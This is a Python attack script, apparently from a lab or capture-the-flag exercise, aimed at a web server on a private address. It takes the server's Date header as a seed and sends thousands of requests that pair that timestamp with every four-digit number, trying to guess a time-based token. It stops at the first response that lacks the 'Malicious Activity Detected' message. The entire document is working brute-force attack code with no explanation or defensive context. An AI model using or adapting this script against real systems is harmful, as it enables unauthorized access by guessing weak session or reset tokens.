
import requests
import time
from email.utils import parsedate_to_datetime

# ==========================================
# CONFIGURATION
# ==========================================

URL = "http://10.0.1.1/"
TIME_WINDOW = 0
TIMEOUT = 10

# ==========================================
# INITIALIZE SESSION
# ==========================================

session = requests.Session()

print("[*] Initializing session...", flush=True)

try:
    response = session.get(
        URL,
        params={"token": "1"},
        timeout=TIMEOUT
    )
except requests.RequestException as error:
    print(f"[-] Connection failed: {error}")
    raise SystemExit(1)

server_date = response.headers.get("Date")

if not server_date:
    print("[-] Server Date header not found.")
    raise SystemExit(1)

timestamp = int(
    parsedate_to_datetime(server_date).timestamp()
)

print(f"[+] Server timestamp: {timestamp}")
print(f"[+] PHPSESSID: {session.cookies.get('PHPSESSID')}")
print(f"[+] Initial status: HTTP {response.status_code}")
print(f"[+] Initial response: {response.text[:200]}")

# ==========================================
# TOKEN VALIDATION
# ==========================================

print("\n[*] Starting token validation...\n", flush=True)

found = False
total_requests = 0
start_time = time.perf_counter()

total_candidates = (TIME_WINDOW * 2 + 1) * 9000

for offset in range(-TIME_WINDOW, TIME_WINDOW + 1):

    current_timestamp = timestamp + offset

    print(f"\n[*] Testing timestamp: {current_timestamp}")

    for random_number in range(1000, 10000):

        token = f"{current_timestamp}{random_number}"
        request_start = time.perf_counter()

        try:
            result = session.get(
                URL,
                params={"token": token},
                timeout=TIMEOUT
            )

        except requests.RequestException as error:
            print(f"\n[-] Request failed: {error}", flush=True)
            raise SystemExit(1)

        request_time = time.perf_counter() - request_start
        total_requests += 1
        elapsed = time.perf_counter() - start_time

        # ==================================
        # REAL-TIME RESPONSE
        # ==================================

        response_text = result.text.strip().replace("\n", " ")[:70]

        print(
            f"\r[{total_requests}/{total_candidates}] "
            f"Token: {token} | "
            f"HTTP: {result.status_code} | "
            f"Time: {request_time:.3f}s | "
            f"Elapsed: {elapsed:.1f}s | "
            f"Response: {response_text:<70}",
            end="",
            flush=True
        )

        if "Malicious Activity Detected" not in result.text:

            print("\n\n[+] DIFFERENT RESPONSE RECEIVED!")
            print(f"[+] Candidate: {token}")
            print(f"[+] HTTP Status: {result.status_code}")
            print(f"[+] Full response:\n{result.text}")

            found = True
            break

    if found:
        break

# ==========================================
# SUMMARY
# ==========================================

print("\n\n========== SUMMARY ==========")
print(f"Total requests: {total_requests}")
print(f"Elapsed time: {time.perf_counter() - start_time:.2f}s")
print(f"Result: {'Candidate found' if found else 'No candidate found'}")
